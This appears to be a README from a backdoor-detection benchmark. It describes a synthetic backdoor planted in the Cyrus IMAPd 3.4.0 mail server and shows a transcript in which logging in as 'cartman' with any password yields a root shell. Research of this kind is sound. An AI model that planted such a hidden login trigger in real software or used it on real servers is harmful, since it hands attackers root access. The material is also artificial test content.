# Cyrus-IMAPd 3.4.0

- **Type**: hidden feature (Reverse shell)
- **Affected versions**: none (synthetic backdoor)

## Backdoor

The command `LOGIN cartman` triggers a reverse-shell in the Cyrus IMAPd mail server.

### Triggering the backdoor

By logging in as `cartman` with any password:

```
$ LD_PRELOAD=./misc/harness.so ./backdoored/imapd -X
Info: Emulating bind on port 12150
info: Emulating getpeername
* OK [CAPABILITY IMAP4rev1 IMAP4rev2 AUTH=SCRAM-SHA-1 AUTH=SCRAM-SHA-256 AUTH=DIGEST-MD5 AUTH=NTLM AUTH=CRAM-MD5 AUTH=LOGIN AUTH=PLAIN ENABLE ID LITERAL+ SASL-IR] 05b394970056 Cyrus IMAP unknown server ready
A LOGIN cartman toto
# whoami
root
```
